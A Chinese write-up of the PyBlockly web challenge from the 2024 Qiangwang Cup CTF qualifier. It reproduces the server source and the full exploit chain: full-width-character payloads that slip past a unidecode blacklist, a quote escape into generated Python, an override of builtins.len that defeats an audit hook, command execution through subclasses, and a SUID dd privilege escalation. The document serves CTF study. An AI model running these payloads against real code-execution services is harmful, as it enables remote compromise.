---
赛事: 强网杯（第八届）
年份: 2024
阶段: 初赛（线上赛，2024-11-02 起，赛程 32 小时）
题目: PyBlockly
方向: Web
来源: https://github.com/CTF-Archives/2024-qwbs8, https://jaspersec.top/posts/357825894.html, https://cn-sec.com/archives/3363093.html, https://blog.wm-team.cn/index.php/archives/85, https://blog.xmcve.com/2024/11/04/强网杯2024-Writeup
抓取时间: 2026-12-13
完整度: 完整
---

# PyBlockly（Web · 强网杯 2024 初赛）

## 题面

> 积木编程

## 分析

题目把 Blockly 积木编译成 Python 再执行：`POST /blockly_json` 收 JSON，`block_to_python()` 递归把 block 转成源码，写进 `run.py` 后 `subprocess.run(['python','run.py'])`。

漏洞点在三处叠加：

- **代码拼接**：`text` 分支是 `code = "'" + unidecode.unidecode(block['fields']['TEXT']) + "'"`，字符串被单引号包起来直接拼进源码 ⇒ 只要 TEXT 里带一个**单引号**就能跳出字符串执行任意语句；

- **字符黑名单**：`blacklist_pattern = r"[!\"#$%&'()*+,-./:;<=>?@[\\\]^_`{|}~]"`，用 `check_for_blacklisted_symbols()` 一票否决。但 `unidecode` 会把全角/中文标点归一成 ASCII —— 所以提交**全角符号**（`’ ＋ （ ） 【 】` 等）即可绕过，归一化之后才变成真正的 `' + ( ) [ ]`；

- **AST 沙箱 + audit hook**：`verify_secure()` 禁 `ast.Import` / `ast.ImportFrom`；`my_audit_hook()` 里 `if len(event_name) > 4: raise`，外加 `popen/input/eval/exec/compile/memoryview` 黑名单。

绕过思路：

1. 先改 `__builtins__.len`：`setattr(vars()[chr(95)*2+'builtins'+chr(95)*2], 'len', bool)` —— 字符串传给 `bool()` 恒为 `True`，`True > 4` 恒 `False`，长度检查死掉（jaspersec 用 `lambda x: 1`，cnsec_wm 用 `bool`，等价）；

2. 不用 `import`：从 `().__class__.__base__.__subclasses__()` 里取 `_wrap_close`（jaspersec）或下标 107 的类（cnsec_wm），走 `__init__.__globals__['system']` / `load_module('os')` 拿命令执行；

3. 多条语句用**全角逗号 `，`** 隔开（归一化成 `,` 后成为元组）。

此法拿到的 shell 是 `nobody`，最后用带 suid 的 `dd` 提权读 flag：`dd if=/flag`。


### 字符绕过 fuzz 脚本

```
def unicode_bypass(payload):  
    waf = "[!\"#$%&'()*+,-./:;<=>?@[\\\]^_`{|}~]" 
    length = 10500 
 for c in waf:  
 for i in range(length):  
 if unidecode.unidecode(chr(i)) == c and ord(c) != i:  
                payload = payload.replace(c, chr(i))  
 break 
 if i == length-1:  
 print(c + " not found.")  
 break 
 return payload
```


### 服务端源码（jaspersec 附录，含全部限制）

```
from flask import Flask, request, jsonify
import re
import unidecode
import ast
import sys
import os
import subprocess
import importlib.util
import json
blacklist_pattern = r"[!\"#$%&'()*+,-./:;<=>?@[\\\]^_`{|}~]"

def module_exists(module_name):
    spec = importlib.util.find_spec(module_name)
 if spec is None:
 return False

 if module_name in sys.builtin_module_names:
 return True

 if spec.origin:
        std_lib_path = os.path.dirname(os.__file__)

 if spec.origin.startswith(std_lib_path) and not spec.origin.startswith(os.getcwd()):
 return True
 return False

def verify_secure(m):
 for node in ast.walk(m):
 match type(node):
 case ast.Import:
 print("ERROR: Banned module ")
 return False
 case ast.ImportFrom:
 print(f"ERROR: Banned module {node.module}")
 return False
 return True

def check_for_blacklisted_symbols(input_text):
 if re.search(blacklist_pattern, input_text):
 return True
 
 else:
 return False

def block_to_python(block):
    block_type = block['type']
    code = ''

 if block_type == 'print':
        text_block = block['inputs']['TEXT']['block']
        text = block_to_python(text_block)
        code = f"print({text})"

 elif block_type == 'math_number':

 if str(block['fields']['NUM']).isdigit():
            code = int(block['fields']['NUM'])
 else:
            code = ''
 elif block_type == 'text':
 if check_for_blacklisted_symbols(block['fields']['TEXT']):
            code = ''
 else:
            code = "'" + unidecode.unidecode(block['fields']['TEXT']) + "'"
 elif block_type == 'max':

        a_block = block['inputs']['A']['block']
        b_block = block['inputs']['B']['block']
        a = block_to_python(a_block)
        b = block_to_python(b_block)
        code = f"max({a}, {b})"

 elif block_type == 'min':
        a_block = block['inputs']['A']['block']
        b_block = block['inputs']['B']['block']
        a = block_to_python(a_block)
        b = block_to_python(b_block)
        code = f"min({a}, {b})"

 if 'next' in block:

        block = block['next']['block']

        code += "\n" + block_to_python(block) + "\n"
 else:
 return code
 return code

def json_to_python(blockly_data):
    block = blockly_data['blocks']['blocks'][0]

    python_code = ""
    python_code += block_to_python(block) + "\n"

 return python_code

def do(source_code):
    hook_code = '''
def my_audit_hook(event_name, arg):
    blacklist = ["popen", "input", "eval", "exec", "compile", "memoryview"]
    if len(event_name) > 4:
        raise RuntimeError("Too Long!")
    for bad in blacklist:
        if bad in event_name:
            raise RuntimeError('Operation not permitted: {}'.format(event_name))
            #raise RuntimeError("No!")

__import__('sys').addaudithook(my_audit_hook)

'''
 print(source_code)
    code = hook_code + source_code
    tree = compile(source_code, "run.py", 'exec', flags=ast.PyCF_ONLY_AST)
 try:
 if verify_secure(tree):
 with open("run.py", 'w') as f:
                f.write(code)
            result = subprocess.run(['python', 'run.py'], stdout=subprocess.PIPE, timeout=5).stdout.decode("utf-8")
            os.remove('run.py')
 return result
 else:
 return "Execution aborted due to security concerns."
 except:
        os.remove('run.py')
 return "Timeout!"

def blockly_json():
    blockly_data = request.get_data()
 print(type(blockly_data))
    blockly_data = json.loads(blockly_data.decode('utf-8'))
 print(blockly_data)
 try:
        python_code = json_to_python(blockly_data)
 return do(python_code)
 except Exception as e:
 return jsonify({"error": "Error generating Python code", "details": str(e)})

def unicode_bypass(payload):
    waf = "[!\"#$%&'()*+,-./:;<=>?@[\\\]^_`{|}~]"
    length = 10500
 for c in waf:
 for i in range(length):
 if unidecode.unidecode(chr(i)) == c and ord(c) != i:
                payload = payload.replace(c, chr(i))
 break
 if i == length-1:
 print(c + " not found.")
 break
 return payload

payload = "');__builtins__.len = lambda x: 1;[ x.__init__.__globals__ for x in ''.__class__.__base__.__subclasses__() if x.__name__=='_wrap_close'][0]['system']('whoami')#'"
payload = "');__builtins__.len = lambda x: 1;[ x.__init__.__globals__ for x in ''.__class__.__base__.__subclasses__() if x.__name__=='_wrap_close'][0]['system']('ls -la /')#'"
payload = "');__builtins__.len = lambda x: 1;[ x.__init__.__globals__ for x in ''.__class__.__base__.__subclasses__() if x.__name__=='_wrap_close'][0]['system']('find / -user root -perm -4000 -print 2>/dev/null')#'"
payload = "');__builtins__.len = lambda x: 1;[ x.__init__.__globals__ for x in ''.__class__.__base__.__subclasses__() if x.__name__=='_wrap_close'][0]['system']('LFILE=/flag && dd if=$LFILE')#'"
payload = unicode_bypass(payload)

post_data = """{"blocks":{"languageVersion":0,"blocks":[{"type":"print","id":"=,2Vdt^u?s)z/Q=Fb/[Y","x":33,"y":162,"inputs":{"TEXT":{"block":{"type":"text","fields":{"TEXT":"%s"}}}}}]}}""" % (payload)
print(post_data)
```


## 利用步骤（全角 payload）

先探数据：

```
"TEXT":"’＋str（vars（））＋‘"
```


拼接多语句（`’` 逃逸单引号，`，` 当分隔）：

```
"TEXT":"’＋str（1）），print（123），print（‘"
```


覆盖 `len` 绕过 audit hook：

```
setattr（vars（）【chr（95）＋chr（95）＋’builtins‘＋chr（95）＋chr（95）】，‘len’，bool）
```


最终 RCE payload（一次打满：逃逸 + 改 len + 取 subclasses 执行）：

```
"TEXT":"’＋str（1）），setattr（vars（）【chr（95）＋chr（95）＋’builtins‘＋chr（95）＋chr（95）】，“len”，lambda x：1），print（getattr（getattr（getattr（getattr（（），chr（95）＋chr（95）＋’class‘＋chr（95）＋chr（95）），chr（95）＋chr（95）＋’base‘＋chr（95）＋chr（95）），chr（95）＋chr（95）＋’subclasses‘＋chr（95）＋chr（95））（）【107】，’load‘＋chr（95）＋’module‘）（‘os’）。system（‘whoami’）），print（‘"
```


等价的 ASCII 版思路（jaspersec，经 `unicode_bypass()` 逐字符替换成全角）：

```
');__builtins__.len = lambda x: 1;[ x.__init__.__globals__ for x in ''.__class__.__base__.__subclasses__() if x.__name__=='_wrap_close'][0]['system']('LFILE=/flag && dd if=$LFILE')#'
```


提交体：
```
{"blocks":{"languageVersion":0,"blocks":[{"type":"print","id":"x","x":33,"y":162,"inputs":{"TEXT":{"block":{"type":"text","fields":{"TEXT":"<上面的 payload>"}}}}}]}}
```


### audit hook 原样（对照用）

```
def my_audit_hook(event_name, arg):
    print('[INFO] event_name: ',event_name)
    blacklist = ["popen", "input", "eval", "exec", "compile", "memoryview"]
    print('[INFO] len(event_name): ',len(event_name))
    if len(event_name) > 4:
        raise RuntimeError("Too Long!")
    for bad in blacklist:
        if bad in event_name:
            print('[INFO] bad:',bad)
            raise RuntimeError("No!")

__import__('sys').addaudithook(my_audit_hook)
setattr(__builtins__,'len',bool)
print([x for x in ().__class__.__base__.__subclasses__() if 'BuiltinImporter' in x.__name__][0].load_module('os').system('whoami'))
```


## flag

公开题解未给出完整 flag 明文（各队只贴了拿到 shell 的 payload）。
